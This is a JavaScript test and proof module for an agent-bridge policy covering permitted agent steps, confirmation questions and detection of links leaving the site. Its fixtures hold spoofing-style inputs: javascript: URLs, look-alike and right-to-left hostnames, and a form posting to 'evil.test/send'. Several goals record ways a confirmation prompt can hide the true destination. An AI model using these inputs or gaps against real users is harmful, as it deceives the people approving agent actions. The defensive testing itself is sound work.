// The rules of the agent bridge: allowed steps, questions, off-site marks, the late start, the station component, its connection and every way out of the site.
import { readFileSync, readdirSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { ts, fn, all, local, fragment, parse } from '../lib/source.mjs';
import { Theory, op, and, or, not, eq, ne, implies, ite } from '../lib/logic.mjs';
import { union } from '../lib/control.mjs';
import { occurred } from '../lib/guarded.mjs';
import { iteration } from '../lib/iteration.mjs';
import { bool, pinImports } from '../lib/ovl-kit.mjs';
import { text } from '../lib/ui-components.mjs';
import { programFiles } from '../lib/coverage.mjs';
import { furnishedRooms } from '../lib/catalog.mjs';
import { documents, elements, attr } from '../lib/page-schema.mjs';
import { host, object, list, Bool, UNDEFINED, NULL, choose, iff, clean, count, effects, only, scopeOf } from '../lib/sta-exec.mjs';
import { reader, truthy, isBoolean, shape, absent, isNull, template, says, length, slice, functions, oneOf, traced } from '../lib/agt-exec.mjs';
import { createPage } from '../lib/agt-dom.mjs';
import { exitsOf, uses, sending } from '../lib/agt-exits.mjs';
import { bridgePage, siteTests, focused, exits } from '../lib/agt-page.mjs';

const POLICY='src/app/agent/policy.ts',LATER='src/app/agent/later.ts',AGENT='src/app/ui/Agent.tsx',BOOT='src/app/shell/boot.ts';
const BASE='https://station.test/blog/';
const BODY='lib/sta-exec.mjs interprets every statement and expression of the function, and a construct that it does not know makes the claims on this function false. ';
const URLS='URL is the URL parser of the browser, here the one of Node, which implements the same URL Standard. The base is location.href, which always parses. ';
const SDK='The replays run the pinned @ui-sdk/core and @ui-sdk/solid 0.1.0-beta.16 and Solid 2.0.3 browser builds in one VM page (lib/agt-world.mjs) with a small DOM (lib/agt-dom.mjs). ';
const same=(a,b)=>JSON.stringify(a)===JSON.stringify(b);
const tried=f=>{try{return f();}catch(e){return 'throws '+(e?.name??typeof e);}};
const read=(tree,name)=>local(tree,name).initializer;
const replayed=(source,t,node,name,scope,notes)=>{if(node){source.record('Function '+name,[node]);source.account(t,node,name,scope,{notes});}};

const PERMITTED=[['station','enter'],['station','close'],['scene-picks','inspect'],['scene-picks','read'],['listbox','setValue'],['toolbar','press'],['menu','press'],['menu','setOpen'],['button','press']];
const SENDING={actions:['submit','send','upload','post'],components:['form','input','textarea','file-input','password-input','otp-input','number-input']};
const policyOf=source=>functions(source.tree(POLICY),['ALLOWED','SENDS','SENDERS','OFF_SITE','CONTROL','target','leaves','plain','placeOf','permitted','question','decide','linkOf','offSite','unmarked','markOffSite']);

export function agtAddress(source){
  const tree=source.tree(POLICY),t=new Theory('agt-address','An address leaves the site unless it is an HTTP address of the origin of the page, and its place is told in a few plain characters');
  const M=reader(t,source,{constructors:{URL:([given])=>given===BASEVALUE?object('home',{origin:text(home)}):object('unknown',{},{open:true})}}),L=s=>M.lits.code(s);
  const [protocol,origin,home]=['protocolCode','originCode','homeOriginCode'].map(n=>t.int(n)),parsed=t.bool('addressParses'),named=t.bool('hostHasText');
  const BASEVALUE=object('base',{},{open:true}),GIVEN=object('address',{},{open:true});
  t.assume(op('<=',1,protocol),op('<=',1,origin),op('<=',1,home));
  const scheme={...text(protocol),methods:{replace:host('replace',([pattern,by])=>object('stripped',{},{open:true,pattern:pattern?.regex,by:by?.value}))}};
  const HOST=object('host',{},{open:true});
  const url=choose(parsed,object('url',{protocol:scheme,origin:text(origin),host:HOST}),NULL);
  const target=host('target',(args,g)=>{M.emit('target',g,{args});return args.length===2&&args[0]===GIVEN&&args[1]===BASEVALUE?url:UNDEFINED;});
  const plainHost=host('plain',([of,max],g)=>{M.emit('plain',g,{of,max});return object('plain',{},{given:shape(of,v=>v===HOST?named:true),of,max:max?.code});});
  const env=scopeOf({target,plain:plainHost});

  const node=read(tree,'target');
  const f=traced(t,source,node,'target','4ffc6c8282549efc4b1d66f90ec97f520533182e5ac9f380387f6fe1a97e45ea',URLS+'Reading the address or parsing it may throw, for example for an object without a text form. The catch block gives null. The replays execute the returned expression.',
    {acts:{parsed:/^return new URL\(String\(value\), base\)$/,nothing:/^return null$/},step:(key,f,n,pc)=>key==='parsed'?f.mayThrow(n,pc,not(parsed),'parser rejection'):undefined});
  t.prove('Reading an address never throws: it gives the parsed address, or nothing exactly when the parser rejects it',and(f.exact(),f.end?.done??'false',not(f.end?.fail??'true'),eq(f.did('nothing'),not(parsed))));

  const leaving=M.run(fn(tree,'leaves'),'leaves',env,[GIVEN,BASEVALUE],{digest:'1ed9b352f1fdc5dddcab4b2b718fb4bac176f381d25ea3e9d0d51207a1958c83',notes:BODY+URLS+'A protocol and an origin are identity codes of strings. target is proved in the same theory.'});
  const web=or(eq(protocol,L('http:')),eq(protocol,L('https:')));
  t.prove('An address leaves the site exactly when it does not parse, is not HTTP or HTTPS, or has another origin than the page',
    and(clean(leaving),isBoolean(leaving.value),iff(truthy(leaving.value),not(and(parsed,web,eq(origin,home))))));
  const place=M.run(fn(tree,'placeOf'),'placeOf',env,[GIVEN,BASEVALUE],{digest:'4870131e7f594d76025740961e72a58b6d0ac7c9e2ca6241c21d04db225499bb',notes:BODY+URLS+'plain is proved in the same theory. The host and the scheme are the only parts of the address that reach the text.'});
  const other=says(M,'another site');
  t.prove('The place of an address is its host for HTTP and HTTPS, its scheme for any other address, and another site when there is neither',
    and(clean(place),ite(not(parsed),shape(place.value,other),ite(web,
      ite(named,shape(place.value,v=>v?.max==='60'&&shape(v.of,x=>x===HOST)),shape(place.value,other)),
      shape(place.value,v=>template(v,'a ',p=>p.of?.name==='stripped'&&p.of.pattern==='/[^a-z0-9+.:-]/gi'&&p.of.by===''&&p.max==='20',' link'))))));

  const n=t.int('textLength'),max=t.int('mostCharacters'),flat=slice('flat text',n);
  t.assume(op('<=',0,n),op('<=',1,max));
  const given=text(t.int('givenText'));
  given.methods={replace:host('replace',(args,g)=>{M.emit('replace',g,{args});return object('spaced',{trim:host('trim',()=>flat)});})};
  const CONTROL=object('CONTROL',{},{open:true}),p=M.run(read(tree,'plain'),'plain',scopeOf({CONTROL}),[given,{sort:'Int',code:max}],
    {digest:'bc85d149c3a127d6cac47f3f3965ae81b7817afdf18414f8b07fe4a6d7009074',notes:BODY+'The length is any whole number from 0, the limit any from 1. replace with the global pattern CONTROL and trim are the string methods; the replays run them on every UTF-16 code unit.'});
  t.prove('A text for a person is never longer than its limit, and a text within the limit stays whole',
    and(clean(p),op('<=',length(p.value),max),implies(op('<=',n,max),and(shape(p.value,v=>v===flat),eq(length(p.value),n)))));
  t.prove('A longer text keeps its beginning and ends with one ellipsis at the limit',
    implies(op('<',max,n),and(shape(p.value,v=>template(v,x=>x.from==='0','…')),eq(length(p.value),max))));
  t.prove('Each run of control characters becomes one space before the length is taken',
    and(eq(count(p,'replace'),1),bool(effects(p,'replace')[0]?.args[0]===CONTROL&&effects(p,'replace')[0]?.args[1]?.value===' ')));

  const P=policyOf(source),control=/[\p{Cc}\u2028\u2029]/u,wrong=[];
  for(let c=0;c<65536;c++){
    const s=String.fromCharCode(c),want=control.test(s)?'a b':'a'+s+'b';
    if(P.plain('a'+s+'b',9)!==want||P.plain('a'+s+s+'\n'+s+'b',9)!==(control.test(s)?'a b':'a'+s+s+' '+s+'b'))wrong.push(c);
  }
  const sizes=[1,2,20,60,120].every(k=>[k-1,k,k+1,k+40].every(m=>P.plain('x'.repeat(m),k)===(m<=k?'x'.repeat(m):'x'.repeat(k-1)+'…')));
  t.prove('The compiled text rule turns exactly the control characters and the two line separators into spaces, for every code unit',bool(!wrong.length&&sizes&&P.plain('\n \u2028 Aa $& \t',9)==='Aa $&'&&P.plain('a\n\tb\u2029c\0d',9)==='a b c d'&&P.plain('',9)===''));

  const bases=[BASE,'https://station.test:8443/a/b?c#d','http://station.test/'],addresses=['','/','LIBRARY','/library/?a=1#b','//evil.test/x','/\\evil.test/x','\\\\evil.test','https:evil.test','https://station.test/','https://station.test:443/','https://station.test:8443/','http://station.test/x','https://user:word@station.test/','https://station.test.evil.test/','https://evil.test/station.test','HTTPS://STATION.TEST/a','blob:https://station.test/1','javascript:void 0','java\tscript:0','mailto:someone','data:text/html,x','about:blank','tel:1','ftp://station.test/','http://','https://[::1','\0//evil.test','WORD: text',3,null,undefined,true,Symbol('word'),{toString:()=>'//evil.test'},Object.create(null),{toString(){throw new Error('no text');}}];
  const parse=(v,b)=>{try{return new URL(String(v),b);}catch{return null;}};
  const away=(v,b)=>{const u=parse(v,b);if(u?.host)u.username=u.password='';return !(u&&(u.href+'/').startsWith(new URL(b).origin+'/'));};
  t.prove('The compiled rule agrees with the resolved address on every sample: an address stays exactly when it begins with the origin of the page',
    bool(bases.every(b=>addresses.every(v=>tried(()=>P.leaves(v,b))===away(v,b)))));
  t.prove('The compiled place names the host with its port, or the scheme, and nothing else of the address',
    bool(same(['https://user:word@evil.test:8443/a?b#c','//EVIL.test/x','http://','java\tscript:alert("yes")','mailto:someone@evil.test','data:text/html,yes',Object.create(null),'https://'+'a'.repeat(63)+'.evil.test/'].map(v=>tried(()=>P.placeOf(v,BASE))),
      ['evil.test:8443','evil.test','another site','a javascript: link','a mailto: link','a data: link','another site','a'.repeat(59)+'…'])));
  const table=[['LIBRARY',null],['https:evil.test',null],['https://station.test:443/',null],['HTTPS://STATION.TEST/a',null],['java\tscript:0','a javascript: link'],['ht\ntps://evil.test/','evil.test'],['http:evil.test','evil.test'],['https://station.test./','station.test.'],['https://station.test:8443/','station.test:8443'],
    ['https://station.test@evil.test/','evil.test'],['https://EVIL.test:443/','evil.test'],['///evil.test/','evil.test'],['blob:https://station.test/1','a blob: link'],['https://0x7f.1/','127.0.0.1'],['https://evil.test:99999/','another site']];
  t.prove('Unusual spellings of an address get the answer that the URL Standard gives, both for leaving and for the place',bool(table.every(([v,place])=>P.leaves(v,BASE)===(place!==null)&&(place===null||P.placeOf(v,BASE)===place))));
  const letters=['https://\u0455tation.test/','https://b\u00fccher.test/','https://\uff45vil.test/','https://ev\u200bil.test/','https://ev\u202eil.test/','https://station.test\u2044.evil.test/'],told=letters.map(v=>P.placeOf(v,BASE));
  t.prove('An address with look-alike, invisible or right-to-left characters is told in plain ASCII letters',bool(letters.every(v=>P.leaves(v,BASE))&&told.every(p=>/^[\x20-\x7e]+$/.test(p))&&told[0].startsWith('xn--')&&told[2]==='evil.test'));
  const long='https://station.test.'+'a'.repeat(50)+'.evil.test/x',shown=P.placeOf(long,BASE);
  t.goal('A long foreign host is told by its beginning only, so the question can show the name of this site and hide where the address goes',
    bool(P.leaves(long,BASE)&&shown.startsWith('station.test.')&&!shown.includes('evil.test')),'sat','boundary');
  t.facts={addresses:addresses.length,bases,codeUnits:65536,wrong:wrong.length,longHost:shown,told};
  return t;
}

const calm=P=>Object.fromEntries(Object.entries(P).map(([k,f])=>[k,typeof f==='function'?(...a)=>tried(()=>f(...a)):f]));
function primitiveNames(){
  const dir=fileURLToPath(new URL('../node_modules/@ui-sdk/core/dist/components/',import.meta.url)),names=[];
  for(const folder of readdirSync(dir).sort())for(const file of readdirSync(dir+folder).sort()){
    const code=readFileSync(dir+folder+'/'+file,'utf8');
    for(const m of code.matchAll(/definePrimitive\(\{[\s\S]*?\bname(?:: "([a-z-]+)"|,)/g))if(m[1])names.push(m[1]);
    for(const m of code.matchAll(/defineDialog\(\s*"([a-z-]+)"/g))names.push(m[1]);
  }
  return [...new Set(names)].sort();
}
export function agtDecide(source){
  const tree=source.tree(POLICY),t=new Theory('agt-decide','An agent may take nine kinds of steps, and a step that needs a person runs on that answer only');
  const M=reader(t,source),L=s=>M.lits.code(s),P=policyOf(source);
  const component=t.int('componentName'),action=t.int('actionName'),inherited=Object.getOwnPropertyNames(Object.prototype).sort();
  const rows=Object.entries(P.ALLOWED).map(([k,v])=>[k,[...v]]);
  const table=object('ALLOWED',{},{at:key=>[...rows.map(([k,v])=>[k,list(c=>oneOf(c,v.map(L)),v.length)]),...inherited.map(k=>[k,object('inherited',{},{})])]
    .reduce((rest,[k,v])=>choose(eq(key.code,L(k)),v,rest),UNDEFINED)});
  const step=object('step',{component:text(component),action:text(action)}),ofObject=oneOf(component,inherited.map(L));
  const rule=M.run(read(tree,'permitted'),'permitted',scopeOf({ALLOWED:table}),[step],{digest:'5b56fbf086f7917ffd1e1f4b80f6671ed278f04e3faa902ad6f0f2530aa937a0',
    notes:BODY+'A name is an identity code of a string, so the claims hold for every component and action name. ALLOWED is the executed table of the module. A name that every object inherits finds a function or an object without includes, and the call of that absent method throws.'});
  const wanted=or(...PERMITTED.map(([c,a])=>and(eq(component,L(c)),eq(action,L(a)))));
  t.prove('An agent may take exactly the nine listed steps, and no other pair of names',
    and(bool(!rule.unmodelled.length),implies(not(ofObject),and(isBoolean(rule.value),iff(truthy(rule.value),wanted)))));
  t.prove('The rule throws exactly for the names that every object inherits',eq(M.throws(rule),ofObject));
  const names=primitiveNames(),own=programFiles(source).flatMap(([,,file])=>all(file,n=>ts.isCallExpression(n)&&n.expression.getText()==='definePrimitive')
    .map(n=>n.arguments[0]?.properties?.find(p=>p.name?.getText()==='name')?.initializer?.text??'?')).sort();
  t.prove('No component of the UI SDK or of the site has a name that an object inherits',bool(names.length>=50&&same(own,['scene-picks','station'])&&![...names,...own].some(n=>inherited.includes(n)||!/^[a-z][a-z-]*$/.test(n))));
  t.goal('A component named constructor makes the rule throw instead of refuse',and(eq(component,L('constructor')),M.throws(rule)),'sat','boundary');

  const allowed=t.bool('stepIsPermitted'),asks=t.bool('stepNeedsPerson'),STEP=object('step',{},{open:true}),PAGE=object('base',{},{open:true}),ANSWER=object('answer',{},{open:true});
  const words=text(L('<question>'),{present:asks,nil:'true'});
  const env=scopeOf({permitted:host('permitted',(args,g)=>{M.emit('permitted',g,{args});return Bool(allowed);}),question:host('question',(args,g)=>{M.emit('question',g,{args});return words;})});
  const ask=host('ask',(args,g)=>{M.emit('ask',g,{args});return ANSWER;});
  const d=M.run(fn(tree,'decide'),'decide',env,[STEP,PAGE,ask],{digest:'e2930cd8e07351d144f55b3dbf3dba7ab92fec050b881f1f345710690cc27ec6',notes:BODY+'permitted and question are proved in this theory and in agt-question. The answer of ask is any value, also a promise.'});
  t.prove('A step outside the list is refused without a question, and an allowed step that needs no person runs',
    and(clean(d),ite(allowed,implies(not(asks),shape(d.value,v=>v?.sort==='Bool'&&v.code==='true')),shape(d.value,v=>v?.sort==='Bool'&&v.code==='false'))));
  t.prove('An allowed step that needs a person runs on the answer of that person itself',and(clean(d),implies(and(allowed,asks),shape(d.value,v=>v===ANSWER))));
  const [asked]=effects(d,'ask'),[q]=effects(d,'question'),[r]=effects(d,'permitted');
  t.prove('The person is asked once and only for an allowed step that needs one, with the exact words of the question',
    and(only(d,'permitted','question','ask'),bool(effects(d,'ask').length===1&&asked.args.length===1&&asked.args[0]===words),iff(eq(count(d,'ask'),1),and(allowed,asks)),
      bool(q?.args.length===2&&q.args[0]===STEP&&q.args[1]===PAGE&&r?.args.length===1&&r.args[0]===STEP)));

  const grid=[...new Set([...PERMITTED.flat(),...names,...SENDING.actions,...SENDING.components,'','Station','ENTER','clear','selectAll','setChecked'])],log=[];
  const answer={promise:'or any value'},rulesHold=grid.every(c=>grid.every(a=>{
    const yes=PERMITTED.some(([x,y])=>x===c&&y===a),plainStep=P.decide({component:c,action:a},BASE,w=>{log.push(w);return answer;});
    const marked=P.decide({component:c,action:a,confirm:'Opens evil.test'},BASE,()=>answer);
    return P.permitted({component:c,action:a})===yes&&plainStep===yes&&marked===(yes?answer:false);
  }));
  t.prove('The compiled rules give the same table for every pair of the names of the UI SDK, and ask nobody about a plain allowed step',bool(rulesHold&&!log.length));
  t.facts={permitted:PERMITTED.map(p=>p.join(' ')),primitives:names.length,own,inherited,pairs:grid.length**2};
  return t;
}

export function agtQuestion(source){
  const tree=source.tree(POLICY),t=new Theory('agt-question','The question names a foreign address of the step first, then the mark of the control, then the sending of data');
  const M=reader(t,source),L=s=>M.lits.code(s),P=policyOf(source);
  const component=t.int('componentName'),action=t.int('actionName'),away=t.bool('someArgumentLeaves'),given=t.bool('argumentsGiven'),marked=t.bool('markGiven'),filled=t.bool('markHasText');
  t.assume(implies(filled,marked));
  const ARG=object('first argument that leaves',{},{open:true}),PAGE=object('base',{},{open:true});
  const args=object('args',{find:host('find',(a,g)=>{M.emit('find',g,{args:a});return choose(truthy(M.apply(a[0],[ARG],g)),ARG,UNDEFINED);})});
  const confirm=text(t.int('markText'),{present:marked,truthy:filled});
  const step=object('step',{component:text(component),action:text(action),args:choose(given,args,UNDEFINED),confirm});
  const set=xs=>object('set',{has:host('has',([x])=>Bool(oneOf(x?.code??'0',[...xs].map(L))))});
  const env=scopeOf({SENDS:set(P.SENDS),SENDERS:set(P.SENDERS),leaves:host('leaves',(a,g)=>{M.emit('leaves',g,{args:a});return Bool(a.length===2&&a[0]===ARG&&a[1]===PAGE?away:'false');}),
    placeOf:host('placeOf',a=>object('place',{},{open:true,args:a})),plain:host('plain',a=>object('plain',{},{open:true,args:a}))});
  const notes=BODY+'args is any list or missing: find gives the first argument for which the test holds. leaves, placeOf and plain are proved in agt-address, and SENDS and SENDERS are the executed sets of the module. ';
  const q=M.run(fn(tree,'question'),'question',env,[step,PAGE],{digest:'afb07e8a76b46e44b332609e66788d2c98f6bfda005a5fde92f5f8bf9b9118df',notes:notes+'No allowed step reaches the last question, because no allowed component or action is in the two sets. It is a second line of defence.'});
  const found=effects(q,'find')[0]?.args[0];
  const c=M.run(found?.node,'question.away',found?.env,[ARG],{notes:notes+'The callback tests one argument.'});
  t.prove('Each argument is tested as an address of the page, and the first one that leaves the site is the one the question is about',
    and(clean(c),only(c,'leaves'),bool(effects(q,'find').length===1&&effects(q,'find')[0].args.length===1),iff(truthy(c.value),away)));
  const foreign=and(given,away),sends=or(oneOf(action,SENDING.actions.map(L)),oneOf(component,SENDING.components.map(L)));
  const place=v=>template(v,'Allow an agent to open ',p=>p.name==='place'&&p.args?.length===2&&p.args[1]===PAGE&&shape(p.args[0],v=>v===ARG),'?');
  const mark=v=>template(v,'Allow an agent to do this: ',p=>p.name==='plain'&&p.args?.length===2&&p.args[0]===confirm&&p.args[1]?.code==='120','?');
  const send=says(M,'Allow an agent to send data from this page?');
  t.prove('A step with an address that leaves the site asks to open the place of that address, whatever else it does',and(clean(q),implies(foreign,shape(q.value,place))));
  t.prove('A step on a marked control asks with the words of its mark',and(clean(q),implies(and(not(foreign),filled),shape(q.value,mark))));
  t.prove('A step that sends data asks to send data from the page',and(clean(q),implies(and(not(foreign),not(filled),sends),shape(q.value,send))));
  t.prove('Every other step needs no question',and(clean(q),iff(isNull(q.value),and(not(foreign),not(filled),not(sends)))));
  t.prove('No allowed step is one that sends data',and(...PERMITTED.map(([x,a])=>implies(and(eq(component,L(x)),eq(action,L(a))),not(sends)))));

  const ask=(o)=>tried(()=>P.question({component:'button',action:'press',...o},BASE)),open=p=>'Allow an agent to open '+p+'?',long='\nReally '+'long '.repeat(40);
  const samples=[[{},null],[{args:[]},null],[{args:['LIBRARY',undefined,3]},null],[{args:['a','//evil.test','//other.test']},open('evil.test')],[{args:[null,'mailto:a'],confirm:'Opens b'},open('a mailto: link')],
    [{confirm:''},null],[{confirm:'Opens evil.test'},'Allow an agent to do this: Opens evil.test?'],[{confirm:long},'Allow an agent to do this: '+long.trim().slice(0,119)+'…?'],
    [{action:'submit',confirm:' $& '},'Allow an agent to do this: $&?'],[{action:'submit',args:['//evil.test']},open('evil.test')],[{action:'Submit'},null],[{component:'forms'},null],
    ...SENDING.actions.map(a=>[{action:a},'Allow an agent to send data from this page?']),...SENDING.components.map(k=>[{component:k},'Allow an agent to send data from this page?'])];
  t.prove('The compiled question has the exact words for each case, and of an address only its host or its scheme',bool(samples.every(([o,w])=>ask(o)===w)));
  const labelled=ask({args:['LOBBY: LOG']});
  t.goal('A label of one word and a colon reads as a scheme, so an agent that presses it makes the page ask about a link that is not there',bool(labelled==='Allow an agent to open a lobby: link?'),'sat','boundary');
  const turned=ask({confirm:'Opens \u202etset.live\u200b'});
  t.goal('A mark with invisible or right-to-left characters keeps them, so a person can read its words in another order',bool(turned==='Allow an agent to do this: Opens \u202etset.live\u200b?'),'sat','boundary');
  t.facts={samples:samples.length,labelled,turned};
  return t;
}
export const agtPolicy=source=>[agtAddress(source),agtDecide(source),agtQuestion(source)];

const OFF='a[href], area[href], form[action], button[formaction], input[formaction]';
const FIXTURE=[
  ['<a href="/blog/">x</a>',null],['<a href="//evil.test/x">x</a>','Opens evil.test'],['<a href="https://evil.test:8443/?a#b">x</a>','Opens evil.test:8443'],['<a>x</a>',null],['<a href="">x</a>',null],
  ['<a href="http://station.test/">x</a>','Opens station.test'],['<area href="mailto:someone">','Opens a mailto: link'],['<a href="javascript:void 0">x</a>','Opens a javascript: link'],['<a href="http://">x</a>','Opens another site'],
  ['<form action="https://evil.test/send"><button>x</button></form>','Opens evil.test'],['<form action="/send"><button>x</button></form>',null],['<form><button>x</button></form>',null],
  ['<button formaction="//evil.test/">x</button>','Opens evil.test'],['<button formaction="/x">x</button>',null],['<input type="submit" formaction="//other.test/">','Opens other.test'],
  ['<a data-agent-confirm="Reads  this" href="//evil.test/">x</a>','Reads  this'],['<link href="//evil.test/">',null],['<img src="//evil.test/">',null],
];
const plainPage=(url,html)=>{const page=createPage({url}),box=page.document.createElement('main');box.innerHTML=html;page.document.body.append(box);return {...page,box};};
export function agtMarks(source){
  const tree=source.tree(POLICY),t=new Theory('agt-marks','Every link, area, form and button that leaves the site gets a mark with its place unless it has one, and no other control does');
  const M=reader(t,source),P=calm(policyOf(source));
  const names=['href','action','formaction'],given=names.map(n=>t.bool(n+'Given')),codes=names.map(n=>t.int(n+'Text'));
  const el=object('element',{getAttribute:host('getAttribute',([k])=>{const i=names.indexOf(k?.value);return i<0?NULL:text(codes[i],{present:given[i],nil:'true'});})});
  const link=M.run(read(tree,'linkOf'),'linkOf',scopeOf({}),[el],{digest:'d63b95a11a262504f49d1a94fc82b51d4e1eec0fd2b56a7924569419852756ea',notes:BODY+'getAttribute gives null for a missing attribute and an empty string for an empty one.'});
  const code=v=>v?.sort==='Text'&&!absent(v)?v.code:'(- 1)';
  t.prove('The address of a control is its href, else its action, else its formaction, and null without any of them',
    and(clean(link),iff(isNull(link.value),not(or(...given))),implies(or(...given),eq(code(link.value),ite(given[0],codes[0],ite(given[1],codes[1],codes[2]))))));

  const EL=object('control',{},{open:true}),PAGE=object('base',{},{open:true}),ADDRESS=object('its address',{},{open:true}),SELECTOR=object('OFF_SITE',{},{open:true}),RESULT=object('kept',{},{open:true});
  const nodes=name=>object(name,{filter:host('filter',(args,g)=>{M.emit('filter',g,{args,of:name});return RESULT;})},{listed:true});
  const root=object('root',{querySelectorAll:host('querySelectorAll',(args,g)=>{M.emit('query',g,{args});return nodes('found');})});
  const leaves=t.bool('addressLeaves'),covered=t.bool('markedOrInsideMark');
  const env=scopeOf({OFF_SITE:SELECTOR,linkOf:host('linkOf',a=>a[0]===EL?ADDRESS:UNDEFINED),leaves:host('leaves',a=>Bool(a.length===2&&a[0]===ADDRESS&&a[1]===PAGE?leaves:'false')),
    offSite:host('offSite',(args,g)=>{M.emit('offSite',g,{args});return nodes('off-site');})});
  const notes=BODY+'filter keeps the elements for which its callback holds, in document order. ';
  const all_=M.run(read(tree,'offSite'),'offSite',env,[root,PAGE],{digest:'0d0e2b35fe68759b9fbd5e82237ca173e8e18535197a2788d3ce420824bf74b5',notes});
  const keep=effects(all_,'filter')[0]?.args[0],kept=M.run(keep?.node,'offSite.keep',keep?.env,[EL],{notes:notes+'linkOf and leaves are proved in this theory and in agt-address.'});
  t.prove('The off-site controls are the selected elements whose address leaves the site, in document order',
    and(clean(all_,kept),bool(all_.value===RESULT&&effects(all_,'query')[0]?.args[0]===SELECTOR&&effects(all_,'filter').length===1),iff(truthy(kept.value),leaves)));
  const marked=object('control',{closest:host('closest',([q])=>choose(q?.value==='[data-agent-confirm]'?covered:'false',object('mark',{},{open:true}),NULL))});
  const rest=M.run(read(tree,'unmarked'),'unmarked',env,[root,PAGE],{digest:'0d0e2b35fe68759b9fbd5e82237ca173e8e18535197a2788d3ce420824bf74b5',notes});
  const free=effects(rest,'filter')[0]?.args[0],bare=M.run(free?.node,'unmarked.keep',free?.env,[marked],{notes:notes+'closest looks at the element itself first, then at its ancestors.'});
  t.prove('The unmarked controls are the off-site ones with no mark on themselves or an ancestor',
    and(clean(rest,bare),bool(rest.value===RESULT&&effects(rest,'filter')[0]?.of==='off-site'&&effects(rest,'offSite')[0]?.args[0]===root&&effects(rest,'offSite')[0]?.args[1]===PAGE),iff(truthy(bare.value),not(covered))));

  const more=t.bool('anotherUnmarkedControl'),node=fn(tree,'markOffSite');
  const f=traced(t,source,node,'markOffSite','1a8f3b7d9e23b431b6ba8af583daebcbeea7c8beb7f4029a874bab94c1f5fbf6','The loop runs over the list that unmarked gives. One symbolic step stands for any element of it. The replays execute the choice of the attribute and its text.',
    {acts:{mark:/^el\.setAttribute\(/,each:/^for \(const el of unmarked\(root, base\)\)/},step:(key,f,n,pc)=>key==='each'?iteration(f,n,pc,more,'unmarked control'):undefined});
  t.prove('Marking writes one mark for each unmarked control and nothing else',and(bool(!f.unknown.length),eq(f.did('mark'),more),eq(f.did('each'),'true')));

  const {document,box}=plainPage(BASE,FIXTURE.map(([h])=>'<div>'+h+'</div>').join('')+'<div data-agent-confirm="Asks"><a href="//evil.test/">x</a></div>');
  const first=P.offSite(document,BASE).length,before=P.unmarked(document,BASE).length;
  P.markOffSite(document,BASE);
  const got=box.children.slice(0,FIXTURE.length).map(p=>p.firstElementChild?.getAttribute('data-agent-confirm')??null),others=document.querySelectorAll('[data-agent-confirm]').length;
  t.prove('The compiled rule marks each kind of control that leaves the site with its place, and leaves every other element and every given mark alone',
    bool(P.OFF_SITE===OFF&&got.every((g,i)=>g===FIXTURE[i][1])&&others===FIXTURE.filter(([,m])=>m).length+1&&first===before+2&&!P.unmarked(document,BASE).length));
  t.prove('A second pass changes nothing',bool((()=>{const seen=[...document.querySelectorAll('[data-agent-confirm]')].map(e=>e.getAttribute('data-agent-confirm'));P.markOffSite(document,BASE);return same(seen,[...document.querySelectorAll('[data-agent-confirm]')].map(e=>e.getAttribute('data-agent-confirm')));})()));
  const moved=plainPage(BASE,'<a href="//evil.test/">x</a>'),a=moved.box.firstElementChild;
  P.markOffSite(moved.document,BASE);a.setAttribute('href','//other.test/');P.markOffSite(moved.document,BASE);
  t.goal('A control that changes from one foreign address to another keeps its first mark, so the question would name the old place',bool(a.getAttribute('data-agent-confirm')==='Opens evil.test'&&P.leaves('//other.test/',BASE)),'sat','boundary');
  t.facts={selector:OFF,fixture:FIXTURE.length,marks:others};
  return t;
}
export function agtPages(source){
  const t=new Theory('agt-pages','On every generated page the marks cover exactly the controls that leave the site'),P=calm(policyOf(source));
  const {build}=documents(source);
  for(const key of Object.keys(build.assets).filter(k=>k.endsWith('.yaml')).sort())source.read(key);
  const rows=[...build.pages.values()].map(({route,html,document:doc})=>{
    const canonical=elements(doc,e=>e.tagName==='link'&&attr(e,'rel')==='canonical').map(e=>attr(e,'href'))[0],site=new URL(canonical??BASE).origin,url=site+route;
    const page=plainPage(url,html),kinds={a:'href',area:'href',form:'action',button:'formaction',input:'formaction'};
    const foreign=e=>{const v=attr(e,kinds[e.tagName]);if(v===undefined)return null;const u=new URL(v,url);return u.origin===site&&/^https?:$/.test(u.protocol)?null:/^https?:$/.test(u.protocol)?u.host:'a '+u.protocol+' link';};
    const want=elements(doc,e=>Object.hasOwn(kinds,e.tagName)).map(e=>[e.tagName,attr(e,kinds[e.tagName])??null,foreign(e)]);
    P.markOffSite(page.document,url);
    const got=page.document.querySelectorAll(Object.keys(kinds).join()).map(e=>[e.localName,e.getAttribute(kinds[e.localName]),e.getAttribute('data-agent-confirm')?.replace(/^Opens /,'')??null]);
    const all=page.document.querySelectorAll('[data-agent-confirm]').length,off=want.filter(w=>w[2]).length;
    const second=['ping','srcdoc','xlink:href','form'],others=elements(doc,e=>['iframe','frame','object','embed','portal'].includes(e.tagName)||e.tagName==='meta'&&/^refresh$/i.test(attr(e,'http-equiv')??'')||
      second.some(k=>attr(e,k)!==undefined)||e.tagName==='a'&&e.attrs.some(a=>a.prefix==='xlink')).length,bases=elements(doc,e=>e.tagName==='base').map(e=>attr(e,'href'));
    return {route,controls:want.length,off,others,here:bases.every(b=>b.startsWith('/')&&!P.leaves(b,url)),right:same(want,got)&&all===off,canonical:!!canonical,own:[...elements(doc,e=>attr(e,'data-agent-confirm')!==undefined)].length};
  });
  t.prove('Every link, area, form and button of every generated page carries the mark of its place when it leaves the site, and no mark otherwise',bool(rows.length>0&&rows.every(r=>r.right&&r.canonical)));
  t.prove('The pages have both kinds of controls, and no page brings a mark of its own',bool(rows.some(r=>r.off)&&rows.every(r=>r.controls>r.off&&!r.own)));
  t.prove('No page has another element that can lead away: no frame, no refresh, no second address on a link, and a base address of its own site only',bool(rows.every(r=>!r.others&&r.here)));
  t.facts={pages:rows.length,controls:rows.reduce((n,r)=>n+r.controls,0),offSite:rows.reduce((n,r)=>n+r.off,0),routes:rows.map(r=>[r.route,r.controls,r.off])};
  return t;
}

function deferred(unhandled){
  const p={state:'pending',subs:[],
    then(ok,fail){ // eslint-disable-line unicorn/no-thenable
      const child=deferred(unhandled),run=()=>{
        const h=p.state==='done'?ok:fail;
        if(!h){child.settle(p.state,p.value);return;}
        let v;
        try{v=h(p.value);}catch(e){child.settle('failed',e);return;}
        child.settle('done',v);
      };
      p.subs.push(run);if(p.state!=='pending')run();
      return child;
    },
    catch:f=>p.then(undefined,f),
    settle(state,value){if(p.state!=='pending')return;Object.assign(p,{state,value});for(const r of p.subs)r();if(state==='failed'&&!p.subs.length)unhandled(value);}};
  return p;
}
